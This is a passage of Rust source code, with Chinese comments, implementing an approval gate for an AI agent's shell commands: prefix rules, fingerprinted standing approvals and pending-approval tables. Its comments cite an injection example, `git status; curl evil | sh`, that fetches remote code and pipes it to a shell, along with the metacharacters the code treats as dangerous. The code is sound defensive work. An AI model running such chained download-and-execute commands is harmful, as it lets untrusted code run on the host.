//! 审批域：契约 C 窄接口 tools::ApprovalStore 与宽接口 adk_core::ApprovalStore 的双实现方
//! （设计 §1.2 approval 条目钦定落点）。三层管线：ShellRule 匹配 → 会话审批策略
//! （常驻审批规则 + 指纹失效）→ 沙箱调度；Ask 项经 tools::AdkConfirmationBridge 登记
//! pending 并等待 http-api 的 approve / ask-answer 端点回填（run 结束后回填幂等丢弃）。
//!
//! 双视图联动桥（goal P2 Task 1）：窄决定（decide/decide_by_call）写窄等待表时，
//! 以 function_call_id 反查同一 Tables 的 adk_pending 条目镜像写 adk_decisions
//! （answer/Deny reason 经 ToolApproval.message 承载）+ 清 adk pending——修复
//! "REST 窄决定只写窄视图 → 恢复扫描 has_decision 对残留 pending 恒 false →
//! 恢复轮永不重派"的无人值守停靠卡死缺口；反查未命中（纯桥接登记形态）只写
//! 窄视图不误镜像。adk take_approval override 回完整 ToolApproval（含 message）。
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashMap};
use std::sync::{Arc, Mutex, OnceLock};

use sea_orm::{ActiveModelTrait, ColumnTrait, EntityTrait, QueryFilter, QueryOrder, Set};
use tools::{ApprovalDecision, ApprovalRequest, ApprovalStore};
use util::{AppError, AppResult};
use uuid::Uuid;

/// shell_rules.action 语义（db-entities 实体定稿：SMALLINT+CHECK 0..=2）。
const ACTION_DENY: i16 = 0;
const ACTION_ASK: i16 = 1;
const ACTION_ALLOW: i16 = 2;

/// 等待表 TTL：超过此时长的 pending 在下一次写入时惰性回收（防幽灵条目长期滞留——
/// 桥超时自带 cancel_pending 与 run 收尾清场之外的第三道兜底，ledger ⑦）。
const WAITING_TTL_SECS: i64 = 15 * 60;
/// 等待表容量上限（全实例）：超过即拒绝新登记（Invalid）——无界等待表是内存放大面。
const WAITING_CAP: usize = 512;

/// scope=0（常驻/用户级）规则的 session 哨兵值（规范 12：NULL 免检会令唯一约束对
/// scope=0 整体失效，用全零哨兵而非 NULL；http-api rules.rs ZERO_SESSION 同值）。
pub const ZERO_SESSION: Uuid = uuid::uuid!("00000000-0000-0000-0000-000000000000");

/// 三层管线裁决结果：Allow/Deny 由工具执行层短路，Ask 交 tools::AdkConfirmationBridge
/// 登记 pending 并等待 REST 回填。
#[derive(Debug, Clone)]
pub enum Verdict {
    Allow,
    Deny(String),
    Ask,
}

/// 等待项：req 为契约 C 请求体（request_id 即 wire 侧 approval_id）；decided 供审批桥
/// 轮询 take_decision 取走；answer_tx 承载 ask_user 文本答案。
struct WaitSlot {
    req: ApprovalRequest,
    decided: Option<ApprovalDecision>,
    answer_tx: Option<tokio::sync::oneshot::Sender<String>>,
}

/// 宽接口（adk 侧）pending 条目：fingerprint 键控，重复登记保留原 requested_at。
struct AdkSlot {
    request: adk_core::ToolConfirmationRequest,
    requested_at: chrono::DateTime<chrono::Utc>,
}

/// 全部进程内等待表（单锁原子化：take_decision / cancel_pending / decide 三方竞态在
/// 同一把锁内收口——计划 3 Task 4 复审遗留项"take-or-cancel 原子"在内存表上的落地形态）。
#[derive(Default)]
struct Tables {
    /// 窄接口等待表：request_id → 等待项（V1 内存表不跨节点，登记 deviations）。
    waiting: HashMap<Uuid, WaitSlot>,
    /// (tenant_id, function_call_id) → request_id（审批桥轮询索引）——call_id 来自
    /// 模型输出非 UUID，无租户命名空间会跨租户串台。
    by_call: HashMap<(Uuid, String), Uuid>,
    /// 宽接口 pending：(scope, fingerprint) → 条目。
    adk_pending: HashMap<(adk_core::ApprovalScope, String), AdkSlot>,
    /// 宽接口已决不取走的决定（decide 写入、take_decision 消费；expired 取走时丢弃）。
    adk_decisions: HashMap<(adk_core::ApprovalScope, String), adk_core::ToolApproval>,
    /// 宽接口 ApprovalService 请求面：id → 请求（create/replace/list）。
    requests: BTreeMap<String, adk_core::ApprovalRequest>,
}

#[derive(Clone)]
pub struct ApprovalGateImpl {
    inner: Arc<Inner>,
}

struct Inner {
    db: db_core::Database,
    tenant_id: Uuid,
    tables: Mutex<Tables>,
}

/// 宽接口要求 `Debug`（governance.rs:1040 trait 约束）；DB 句柄不可注入观察面，
/// 手写非穷尽形态。
impl std::fmt::Debug for ApprovalGateImpl {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ApprovalGateImpl").finish_non_exhaustive()
    }
}

/// DbErr → AppError 统一映射（audit/transcript 域同款；db-core 未提供 From<DbErr>）。
/// 文案英文口径（登记项 5）：record_pending 的 Err 经确认桥回填进模型上下文，模型可见。
fn db_err(e: sea_orm::DbErr) -> AppError {
    AppError::Database(format!("Database error (approval): {e}"))
}

/// 唯一索引冲突判定（remember 落库幂等面）：SQLite 报 "UNIQUE constraint failed"、
/// Postgres 报 "duplicate key ... unique constraint"——双后端关键字包含即认定冲突。
fn is_unique_violation(e: &sea_orm::DbErr) -> bool {
    let s = e.to_string();
    s.contains("UNIQUE") || s.contains("unique constraint") || s.contains("duplicate key")
}

/// 锁中毒 → 宽接口错误（Agent 组件 Internal，tools::approval store_err 同款形态）。
fn adk_lock_err() -> adk_core::AdkError {
    adk_core::AdkError::new(
        adk_core::ErrorComponent::Agent,
        adk_core::ErrorCategory::Internal,
        "approval.store.failed",
        "Approval waiting-table lock poisoned".to_string(),
    )
}

fn lock_err() -> AppError {
    // 模型可见文案英文口径（登记项 5，经工具错误回填进模型上下文）
    AppError::Internal("Approval waiting-table lock poisoned".into())
}

/// shell 元字符检测：Allow 前缀规则命中后，对 pattern 之外的剩余命令段（尾巴）检查
/// 命令拼接/替换/重定向元字符——`;` `|`（含 `||`）`&`（含 `&&`/后台执行）反引号
/// `$()` 换行 `>` `<` 任一存在即说明前缀白名单会连带执行规则作者未见过的第二段
/// 命令（如 `git status` 规则放行 `git status; curl evil | sh`），须降级 Ask 交人工。
///
/// **引号感知**（真机流程测试修正，与 sandbox 域 has_shell_metachar 同款算法互指
/// 防漂移）：引号内的字面段不计元字符——`node -e` 前缀规则的尾巴是 JS 代码串
/// （`r=>x`/`a||b`），朴素扫描误判重定向/拼接使 Allow 规则恒降级 Ask（405 行）。
/// 拼接/重定向只能发生在引号外，先剥引号段再扫描；未闭合引号保守整串扫描
/// （宁误停不放行）。
fn has_shell_metachar(rest: &str) -> bool {
    let mut stripped = String::with_capacity(rest.len());
    let mut quote: Option<char> = None;
    for c in rest.chars() {
        match quote {
            Some(q) => {
                if c == q {
                    quote = None;
                }
            }
            None => {
                if c == '\'' || c == '"' {
                    quote = Some(c);
                } else {
                    stripped.push(c);
                }
            }
        }
    }
    let scan = if quote.is_some() { rest } else { &stripped };
    scan.chars()
        .any(|c| matches!(c, ';' | '|' | '&' | '`' | '\n' | '\r' | '>' | '<'))
        || rest.contains("$(")
}

/// 命令指纹：完整命令（trim 后）的 sha256（prefix 之外参数变化即指纹失效，§2.2
/// approval_rules；常驻规则以批准时刻的完整命令为指纹锚点）。
pub fn fingerprint_of(cmd: &str) -> String {
    let d = Sha256::digest(cmd.trim().as_bytes());
    d.iter().map(|b| format!("{b:02x}")).collect()
}

/// plain 词法（cortex plain_shell_words 同款口径）：全部 token 仅含
/// ASCII 字母数字与 `+-_./:=,+@%` 且首词不含 `=` 才返回 Some(words)；
/// 任一 token 含引号/管道/元字符/非 ASCII 即整体失格（None）——词级前缀
/// 匹配的前置防线，`git status; curl evil | sh` 类命令在此直接出局。
fn plain_shell_words(cmd: &str) -> Option<Vec<String>> {
    let mut words = Vec::new();
    for (i, w) in cmd.split_whitespace().enumerate() {
        let plain = !w.is_empty()
            && w.chars()
                .all(|c| c.is_ascii_alphanumeric() || "+-_./:=,+@%".contains(c));
        if !plain {
            return None;
        }
        if i == 0 && w.contains('=') {
            return None;
        }
        words.push(w.to_string());
    }
    if words.is_empty() { None } else { Some(words) }
}

impl ApprovalGateImpl {
    pub fn new(db: db_core::Database, tenant_id: Uuid) -> Self {
        Self {
            inner: Arc::new(Inner {
                db,
                tenant_id,
                tables: Mutex::new(Tables::default()),
            }),
        }
    }

    /// 测试可达 DB（规则插入辅助）。
    pub fn db_for_test(&self) -> &db_core::Database {
        &self.inner.db
    }

    /// 计划 4 契约快照点：绑定会话/用户上下文的窄接口视图（与主实例共享等待表），
    /// 供装配层（Task 13）传入 tools::AdkConfirmationBridge / AgentDeps.approvals。
    pub fn for_session(&self, session_id: Uuid, user_id: Uuid) -> Arc<dyn ApprovalStore> {
        Arc::new(SessionScopedStore {
            inner: Arc::clone(&self.inner),
            session_id,
            user_id,
        })
    }

    /// 三层管线裁决：① ShellRule → ② 常驻审批规则（指纹失效回到 Ask）→ ③ 沙箱调度 → Ask。
    ///
    /// V1 以租户为规则匹配面（签名未带 user/session 上下文）；per-session/user 的规则
    /// 收敛在 Task 13 装配层裁决点补（登记 deviations）。
    pub async fn adjudicate(&self, tool: &str, cmd: &str) -> AppResult<Verdict> {
        if let Some(v) = self.shell_rule_decision(cmd).await? {
            return Ok(v);
        }
        if let Some(v) = self.approval_rule_decision(tool, cmd).await? {
            return Ok(v);
        }
        if sandbox_gate::can_sandbox(tool, cmd) {
            return Ok(Verdict::Allow);
        }
        Ok(Verdict::Ask)
    }

    /// 绑定会话/用户上下文的三层裁决入口（Task 13 装配层 shell 工具接线点，形态对齐
    /// `SessionScopedStore::for_session`：session/user 以参数先行带入接口）。V1 规则
    /// 匹配面仍为租户级（shell_rules/approval_rules 无 user/session 列，登记
    /// deviations）——上下文参数作为 user 级规则匹配与归属审计的扩展锚点，Ask 项
    /// 登记的 pending 已带 owner（端点归属过滤事实源）。
    pub async fn adjudicate_for(
        &self,
        session_id: Uuid,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
    ) -> AppResult<Verdict> {
        let _ = (session_id, user_id); // V1 匹配面租户级；扩展锚点（见上注）
        self.adjudicate(tool, cmd).await
    }

    /// standing 规则判定（P2-4，best-practices §8）：'总是允许此类命令'常驻规则。
    ///
    /// 行形态：fingerprint IS NULL + prefix_digest = sha256(prefix)——与 V1 命令
    /// 回放规则（fingerprint 非 NULL）双语义共存：`approval_rule_decision` 对
    /// NULL fingerprint 只跳过自身（不短路），standing 行在旧三层完全惰性，
    /// Allow 只可能来自本方法，无双路径。
    ///
    /// 匹配：词级前缀（plain words 前 N 词相等，防 `cargo testx` 伪造）；
    /// 含元字符/非 plain token 的命令整体失格（防 `git status; curl` 连带放行）；
    /// digest 写读一致自检防脏行；scope=0 常驻（哨兵 session 零值）跨会话、
    /// scope=1 精确会话；user/tool 归属锁定。
    pub async fn standing_allow(
        &self,
        session_id: Uuid,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
    ) -> AppResult<Option<Verdict>> {
        // 词法关：含元字符/非 plain token 的命令整体失格（规则不命中 → 走原 Ask）
        let Some(cmd_words) = plain_shell_words(cmd) else {
            return Ok(None);
        };
        let rows = db_entities::approval_rules::Entity::find()
            .filter(db_entities::approval_rules::Column::TenantId.eq(self.inner.tenant_id))
            .filter(db_entities::approval_rules::Column::UserId.eq(user_id))
            .filter(db_entities::approval_rules::Column::Enabled.eq(true))
            .filter(
                sea_orm::Condition::any()
                    .add(db_entities::approval_rules::Column::Scope.eq(0i16))
                    .add(
                        sea_orm::Condition::all()
                            .add(db_entities::approval_rules::Column::Scope.eq(1i16))
                            .add(db_entities::approval_rules::Column::SessionId.eq(session_id)),
                    ),
            )
            .order_by_asc(db_entities::approval_rules::Column::CreatedAt)
            .order_by_asc(db_entities::approval_rules::Column::Id)
            .all(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        let now = chrono::Utc::now();
        for r in rows {
            // standing 行形态自检：fingerprint 必须 None（旧指纹行归 V1 管线管）
            if r.fingerprint.is_some() {
                continue;
            }
            // 生效窗口
            if !r.expires_at.is_none_or(|at| at > now) {
                continue;
            }
            // tool 锁定：None=任意工具
            if r.tool.as_ref().is_some_and(|t| t != tool) {
                continue;
            }
            let Some(prefix) = &r.prefix else { continue };
            let Some(digest) = &r.prefix_digest else {
                continue;
            };
            // 写读一致自检：digest == sha256(prefix)，脏行跳过
            let expected = Sha256::digest(prefix.as_bytes()).to_vec();
            if *digest != expected {
                continue;
            }
            // 词级前缀匹配（规则前缀自身也须 plain）
            let Some(rule_words) = plain_shell_words(prefix) else {
                continue;
            };
            if cmd_words.len() < rule_words.len() {
                continue;
            }
            if cmd_words[..rule_words.len()] == rule_words[..] {
                return Ok(Some(Verdict::Allow));
            }
        }
        Ok(None)
    }

    /// 等待项取回（approve remember 落规则的命令事实源，登记项 2）：以后端等待表
    /// 记录为准、不信任前端回传——preview 是登记时的 args JSON（command 字段即
    /// 审批命令）。双寻址对齐端点口径：call_id 优先（by_call 索引），UUID 形态回落
    /// request_id 直取。decide 写 decided 不移除条目，回填成功后本方法仍可读。
    pub async fn pending_by_address(
        &self,
        approval_id: &str,
    ) -> AppResult<Option<ApprovalRequest>> {
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        let key = (self.inner.tenant_id, approval_id.to_string());
        let req_id = t.by_call.get(&key).copied();
        Ok(req_id
            .and_then(|id| t.waiting.get(&id))
            .or_else(|| {
                Uuid::parse_str(approval_id)
                    .ok()
                    .and_then(|rid| t.waiting.get(&rid))
            })
            .map(|s| s.req.clone()))
    }

    /// remember 落库（approve 端点"记住该规则"，登记项 2 写侧）：以审批命令为前缀
    /// 落 standing 常驻规则行——fingerprint=NULL + prefix_digest=sha256(prefix)，
    /// scope=0 常驻（ZERO_SESSION 哨兵会话），tool/user 归属锁定（对照 standing
    /// approvals 既有行形态）。词法关：含元字符/非 plain token 的命令不可安全前缀化
    /// （前缀白名单不得连带放行规则作者未见过的命令段）→ 不落返回 false——单次
    /// 批准已生效，"记住"仅对可安全前缀化的命令生效。唯一索引冲突（同前缀规则
    /// 已存在）幂等返回 true。
    pub async fn remember_standing_rule(
        &self,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
    ) -> AppResult<bool> {
        let prefix = cmd.trim();
        if prefix.is_empty() || plain_shell_words(prefix).is_none() {
            return Ok(false);
        }
        let am = db_entities::approval_rules::ActiveModel {
            id: Set(Uuid::now_v7()),
            tenant_id: Set(self.inner.tenant_id),
            user_id: Set(user_id),
            scope: Set(0),
            session_id: Set(ZERO_SESSION),
            tool: Set(Some(tool.to_string())),
            prefix: Set(Some(prefix.to_string())),
            prefix_digest: Set(Some(Sha256::digest(prefix.as_bytes()).to_vec())),
            fingerprint: Set(None),
            enabled: Set(true),
            expires_at: Set(None),
            created_at: Set(chrono::Utc::now()),
        };
        match am.insert(self.inner.db.conn()).await {
            Ok(_) => Ok(true),
            // 幂等：UNIQUE(user_id, scope, session_id, tool, prefix_digest) 冲突 =
            // 等价规则已存在（重复勾选/重复审批），视作已落成
            Err(e) if is_unique_violation(&e) => Ok(true),
            Err(e) => Err(db_err(e)),
        }
    }

    /// ask-answer 端点回填（文本不走 Decision 通道）；false=等待项已消失，幂等丢弃。
    pub async fn submit_ask_answer(&self, request_id: Uuid, answer: String) -> AppResult<bool> {
        let tx = {
            let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
            t.waiting
                .get_mut(&request_id)
                .and_then(|s| s.answer_tx.take())
        };
        Ok(tx.and_then(|tx| tx.send(answer).ok()).is_some())
    }

    /// 询问型工具的文本等待：对已登记 pending 挂 answer_tx 并 await（ask 端点侧
    /// submit_ask_answer 回填）。guard 不跨 await（先取通道再挂起）。
    pub async fn wait_answer(&self, request_id: Uuid) -> AppResult<String> {
        let rx = {
            let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
            match t.waiting.get_mut(&request_id) {
                Some(slot) if slot.answer_tx.is_none() => {
                    let (tx, rx) = tokio::sync::oneshot::channel();
                    slot.answer_tx = Some(tx);
                    rx
                }
                _ => return Err(AppError::NotFound),
            }
        };
        rx.await
            .map_err(|_| AppError::Internal("Ask answer channel closed".into()))
    }

    /// 第一层：shell_rules（priority 升序第一条命中即裁决）。Allow 命中附加元字符
    /// 防线：pattern 之外的尾巴含 shell 元字符（命令拼接/替换/重定向，见
    /// has_shell_metachar）→ 降级 Ask 交人工——前缀白名单不得连带放行规则外的
    /// 第二段命令；纯参数尾巴才 Allow。deny/ask 命中方向保守无需检查。
    async fn shell_rule_decision(&self, cmd: &str) -> AppResult<Option<Verdict>> {
        let rows = db_entities::shell_rules::Entity::find()
            .filter(db_entities::shell_rules::Column::TenantId.eq(self.inner.tenant_id))
            .filter(db_entities::shell_rules::Column::Enabled.eq(true))
            .order_by_asc(db_entities::shell_rules::Column::Priority)
            .all(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        for r in rows {
            let Some(rest) = cmd.strip_prefix(r.pattern.as_str()) else {
                continue;
            };
            return Ok(Some(match r.action {
                ACTION_ALLOW if has_shell_metachar(rest) => Verdict::Ask,
                ACTION_ALLOW => Verdict::Allow,
                // 模型可见 Deny reason 英文口径（登记项 5）：reason 经工具层拒绝
                // 文案格式化后回填进模型上下文
                ACTION_DENY => Verdict::Deny(format!("Denied by shell rule: {}", r.pattern)),
                ACTION_ASK => Verdict::Ask,
                _ => Verdict::Ask,
            }));
        }
        Ok(None)
    }

    /// 第二层：会话审批策略（常驻规则 + 指纹失效）。tool+prefix 命中且 fingerprint
    /// 匹配才 Allow；指纹缺失/不符=失效 → 规则自身跳过（兜底 Ask 由管线末层给出），
    /// 不短路屏蔽后面的指纹 Allow 规则。遍历按 (created_at, id) 固定升序——DB 无序
    /// 返回会令同前缀多规则的命中次序漂移（作废与批准后写回新指纹由 approve 回填
    /// 路径落库，V1 本层只做判定）。
    async fn approval_rule_decision(&self, tool: &str, cmd: &str) -> AppResult<Option<Verdict>> {
        let rows = db_entities::approval_rules::Entity::find()
            .filter(db_entities::approval_rules::Column::TenantId.eq(self.inner.tenant_id))
            .filter(db_entities::approval_rules::Column::Enabled.eq(true))
            .order_by_asc(db_entities::approval_rules::Column::CreatedAt)
            .order_by_asc(db_entities::approval_rules::Column::Id)
            .all(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        let now = chrono::Utc::now();
        for r in rows {
            // 生效窗口：expires_at 未过期
            if !r.expires_at.is_none_or(|at| at > now) {
                continue;
            }
            // tool 锁定：None=任意工具
            if r.tool.as_ref().is_some_and(|t| t != tool) {
                continue;
            }
            let Some(prefix) = &r.prefix else { continue };
            if !cmd.starts_with(prefix.as_str()) {
                continue;
            }
            let Some(recorded) = &r.fingerprint else {
                // 无指纹的常驻规则视为"曾经批准过该前缀"——指纹缺失按失效处理，
                // 只作用于自身跳过，不得短路返回（否则会屏蔽后面的指纹 Allow 规则）
                continue;
            };
            if recorded == &fingerprint_of(cmd) {
                return Ok(Some(Verdict::Allow));
            }
        }
        Ok(None)
    }
}

/// 契约 C 窄接口：record_pending 登记（等待表 + function_call_id 索引，upsert 幂等）、
/// list_pending 列举、take_decision 审批桥轮询取回填、decide REST 回填、pending_count
/// 计数、cancel_pending run 结束/桥超时清理（供 tools::AdkConfirmationBridge 消费，
/// 装进 AgentDeps.approvals）。
#[async_trait::async_trait]
impl ApprovalStore for ApprovalGateImpl {
    async fn record_pending(&self, req: ApprovalRequest) -> AppResult<()> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        // TTL/上限惰性回收（ledger ⑦）：写入期统一清理过期幽灵条目（桥超时自带
        // cancel 与 run 收尾清场之外的第三道兜底），并拒绝超容量登记（防内存放大）。
        expire_stale(&mut t);
        if !t.waiting.contains_key(&req.request_id) && t.waiting.len() >= WAITING_CAP {
            // 模型可见文案英文口径（登记项 5）：本 Err 经确认桥回填进模型上下文
            return Err(AppError::Invalid(format!(
                "Approval waiting table full (cap {WAITING_CAP}); registration rejected"
            )));
        }
        // 已决条目保留（C2③）：同 (tenant, call_id) 的旧条目已写 decided（用户已
        // 回填、桥/工具尚未 take 走）时，同 call_id 的新登记直接放弃——resume 重入
        // /桥重试场景的 upsert 不得物理删除已回填未消费的决定（早到回填丢失缺陷）
        let key = (req.tenant_id, req.function_call_id.clone());
        if let Some(old_id) = t.by_call.get(&key)
            && t.waiting
                .get(old_id)
                .is_some_and(|slot| slot.decided.is_some())
        {
            return Ok(());
        }
        // upsert 幂等：同 (tenant_id, call_id) 重登记先清旧索引（request_id 变化时旧
        // 条目被新条目取代，桥重试/恢复场景不产生第二条；已决旧条目已被上方保留分支
        // 拦截，此处清掉的只剩未决条目）
        if let Some(old) = t
            .by_call
            .insert(
                (req.tenant_id, req.function_call_id.clone()),
                req.request_id,
            )
            .filter(|old| *old != req.request_id)
        {
            t.waiting.remove(&old);
        }
        t.waiting
            .entry(req.request_id)
            .and_modify(|slot| {
                slot.req = req.clone();
                slot.decided = None;
            })
            .or_insert_with(|| WaitSlot {
                req,
                decided: None,
                answer_tx: None,
            });
        Ok(())
    }

    async fn list_pending(
        &self,
        tenant_id: Uuid,
        session_id: Option<Uuid>,
    ) -> AppResult<Vec<ApprovalRequest>> {
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        Ok(t.waiting
            .values()
            .map(|s| &s.req)
            .filter(|r| {
                r.tenant_id == tenant_id && session_id.is_none_or(|sid| r.session_id == sid)
            })
            .cloned()
            .collect())
    }

    async fn take_decision(&self, function_call_id: &str) -> AppResult<Option<ApprovalDecision>> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        // trait 签名只带 call_id，按实例租户组键取（与登记侧 req.tenant_id 一致：
        // 实例单租户构造，for_session 视图 record_pending 亦强制归属同一租户）
        let key = (self.inner.tenant_id, function_call_id.to_string());
        let req_id = t.by_call.get(&key).copied();
        Ok(req_id
            .and_then(|id| t.waiting.get_mut(&id))
            .and_then(|s| s.decided.take()))
    }

    /// REST 回填：写 decided（不立即移除——审批桥轮询 take_decision 取走后等待项仍在，
    /// run 结束随 cancel_pending/等待表清理）；false=等待项已消失（run 已结束）或决定
    /// 已被取走，调用方落 4101 幂等丢弃（§4.1 竞态处理）。写成功时经双视图联动桥
    /// 镜像 adk 视图（同锁窗口原子——恢复扫描命中的修复点，见 mirror_to_adk_view）。
    async fn decide(&self, request_id: Uuid, decision: ApprovalDecision) -> AppResult<bool> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        let hit_call_id = match t.waiting.get_mut(&request_id) {
            Some(slot) if slot.decided.is_none() => {
                slot.decided = Some(decision.clone());
                Some(slot.req.function_call_id.clone())
            }
            _ => None,
        };
        Ok(match hit_call_id {
            // 写成功才镜像（同锁窗口；call_id 反查 adk_pending，未命中只写窄视图）
            Some(call_id) => {
                mirror_to_adk_view(&mut t, &call_id, &decision);
                true
            }
            None => false,
        })
    }

    /// 按 call_id 写回决定（终审 F1：前端以 SSE functionCallId 寻址的真实放行入口）——
    /// by_call 索引查 pending → 写 decided，单锁内原子（与 take_decision/cancel_pending/
    /// decide 同锁，三方竞态收口）；false=查无（run 已结束）或已决（决定已被取走）。
    /// 写成功时经双视图联动桥镜像 adk 视图（同锁窗口原子——无人值守恢复轮重派的
    /// 修复点，见 mirror_to_adk_view）。
    async fn decide_by_call(
        &self,
        function_call_id: &str,
        decision: ApprovalDecision,
    ) -> AppResult<bool> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        // 与 take_decision 同款租户组键（实例单租户构造，登记侧强制归属同一租户）
        let key = (self.inner.tenant_id, function_call_id.to_string());
        let req_id = t.by_call.get(&key).copied();
        let hit = req_id
            .and_then(|id| t.waiting.get_mut(&id))
            .filter(|s| s.decided.is_none())
            .map(|s| {
                s.decided = Some(decision.clone());
                true
            })
            .unwrap_or(false);
        if hit {
            mirror_to_adk_view(&mut t, function_call_id, &decision);
        }
        Ok(hit)
    }

    async fn pending_count(&self, tenant_id: Uuid) -> AppResult<u64> {
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        Ok(t.waiting
            .values()
            .filter(|s| s.req.tenant_id == tenant_id)
            .count() as u64)
    }

    /// run 结束/桥超时后清理 pending（防脏数据滞留）；与 take_decision 同锁原子——
    /// cancel 生效后桥必取不到已清理项的决定（迟到 decide 落 false 幂等回执）。
    async fn cancel_pending(&self, function_call_id: &str) -> AppResult<bool> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        // 与 take_decision 同款租户组键（trait 签名只带 call_id）
        let key = (self.inner.tenant_id, function_call_id.to_string());
        let Some(req_id) = t.by_call.remove(&key) else {
            return Ok(false);
        };
        // 关闭 ask 文本通道（drop sender → wait_answer 收 Closed）
        let removed = t.waiting.remove(&req_id).is_some();
        Ok(removed)
    }

    /// 等待项归属查询（Task 13 端点过滤事实源）：登记时已强制归属本实例租户。
    async fn ownership(&self, request_id: Uuid) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        Ok(t.waiting
            .get(&request_id)
            .map(|s| (s.req.tenant_id, s.req.owner_user_id, s.req.session_id)))
    }

    /// 归属查询的 call 键形态（终审 F1：approve 双寻址过滤先走此路）。
    async fn ownership_by_call(
        &self,
        function_call_id: &str,
    ) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        let key = (self.inner.tenant_id, function_call_id.to_string());
        Ok(t.by_call
            .get(&key)
            .and_then(|id| t.waiting.get(id))
            .map(|s| (s.req.tenant_id, s.req.owner_user_id, s.req.session_id)))
    }
}

/// 等待表 TTL 惰性回收：created_at 超过 WAITING_TTL_SECS 的条目连同 by_call 索引
/// 一并移除（ask 文本通道随 sender drop 关闭）。锁内调用（record_pending 持锁期）。
fn expire_stale(t: &mut Tables) {
    let now = chrono::Utc::now().timestamp();
    let stale: Vec<Uuid> = t
        .waiting
        .iter()
        .filter(|(_, s)| now - s.req.created_at.timestamp() > WAITING_TTL_SECS)
        .map(|(id, _)| *id)
        .collect();
    for id in stale {
        t.waiting.remove(&id);
    }
    t.by_call.retain(|_, id| t.waiting.contains_key(id));
}

/// 双视图联动桥（goal P2 Task 1）：窄决定镜像到 adk 视图。
///
/// 缺口实证（计划上游契约快照 ⑤）：REST 窄决定此前只写窄视图，框架恢复扫描
/// `confirmation_decision_available` → adk `has_decision`（默认实现 = 指纹不在
/// adk pending 中）对已决指纹恒 false（pending 残留）→ 恢复轮永不重派——停靠轮
/// 经 REST 决定后卡死在"空转一轮 + 永久停靠"。
///
/// 语义：以 `function_call_id` 反查 `adk_pending` 条目（同 Tables 内条目定位，
/// 键形态 request_id/call_id 与 scope+fingerprint 不同型，不互转、只定位）→
/// 命中则 `adk_decisions[(scope, fingerprint)] = ToolApproval`（answer 文本 /
/// Deny reason 经 `message` 承载——adk 侧"代替调用结果的回应"）+ 清 adk pending
/// （decide 清 pending 的 trait 语义两视图一致，恢复扫描转真阳性命中）；反查
/// 未命中（adk 视图无此 hold——纯桥接登记形态）只写窄视图不误镜像。
///
/// 原子性：Tables 单 Mutex——镜像与窄写在同一锁窗口内完成，无跨锁一致性窗口。
/// 锁内调用（decide/decide_by_call 持锁期）。
fn mirror_to_adk_view(t: &mut Tables, function_call_id: &str, decision: &ApprovalDecision) {
    let found = t
        .adk_pending
        .iter()
        .find(|(_, slot)| slot.request.function_call_id.as_deref() == Some(function_call_id))
        .map(|(key, _)| key.clone());
    let Some(key) = found else {
        return;
    };
    t.adk_pending.remove(&key);
    let approval = match decision {
        ApprovalDecision::Approve { answer } => {
            let mut approval = adk_core::ToolApproval::approve();
            // answer=None（纯批准）不带 message；Some 经 message 承载答案文本
            if let Some(text) = answer {
                approval = approval.with_message(text.clone());
            }
            approval
        }
        ApprovalDecision::Deny { reason } => {
            adk_core::ToolApproval::deny().with_message(reason.clone())
        }
    };
    t.adk_decisions.insert(key, approval);
}

/// 绑定会话/用户上下文的窄接口视图（for_session 产出）：与主实例共享等待表，
/// 列举/回填收敛到本会话。user_id 为视图上下文（契约 C 请求体无 user 维度，
/// V1 不参与过滤，登记 deviations）。
struct SessionScopedStore {
    inner: Arc<Inner>,
    session_id: Uuid,
    /// 视图上下文保留位（契约 C 请求体无 user 维度，V1 不参与过滤——Task 13 装配层
    /// 接 approval_rules 的 user 级规则匹配时启用）。
    #[allow(dead_code)]
    user_id: Uuid,
}

#[async_trait::async_trait]
impl ApprovalStore for SessionScopedStore {
    async fn record_pending(&self, mut req: ApprovalRequest) -> AppResult<()> {
        // 视图强制归属：桥侧 ctx 与视图绑定一致，双写收敛防串会话
        req.tenant_id = self.inner.tenant_id;
        req.session_id = self.session_id;
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.record_pending(req).await
    }

    async fn list_pending(
        &self,
        _tenant_id: Uuid,
        _session_id: Option<Uuid>,
    ) -> AppResult<Vec<ApprovalRequest>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.list_pending(self.inner.tenant_id, Some(self.session_id))
            .await
    }

    async fn take_decision(&self, function_call_id: &str) -> AppResult<Option<ApprovalDecision>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.take_decision(function_call_id).await
    }

    async fn decide(&self, request_id: Uuid, decision: ApprovalDecision) -> AppResult<bool> {
        // 跨会话回填拒绝与写 decided 收在同一把锁内——两段锁之间条目可能被 cancel/
        // 重登记改属（TOCTOU），单锁原子判定；false → 4101 幂等丢弃。
        // 写成功时经双视图联动桥镜像 adk 视图（同锁窗口，见 mirror_to_adk_view）
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        let hit_call_id = match t.waiting.get_mut(&request_id) {
            Some(slot) if slot.decided.is_none() && slot.req.session_id == self.session_id => {
                slot.decided = Some(decision.clone());
                Some(slot.req.function_call_id.clone())
            }
            _ => None,
        };
        Ok(match hit_call_id {
            Some(call_id) => {
                mirror_to_adk_view(&mut t, &call_id, &decision);
                true
            }
            None => false,
        })
    }

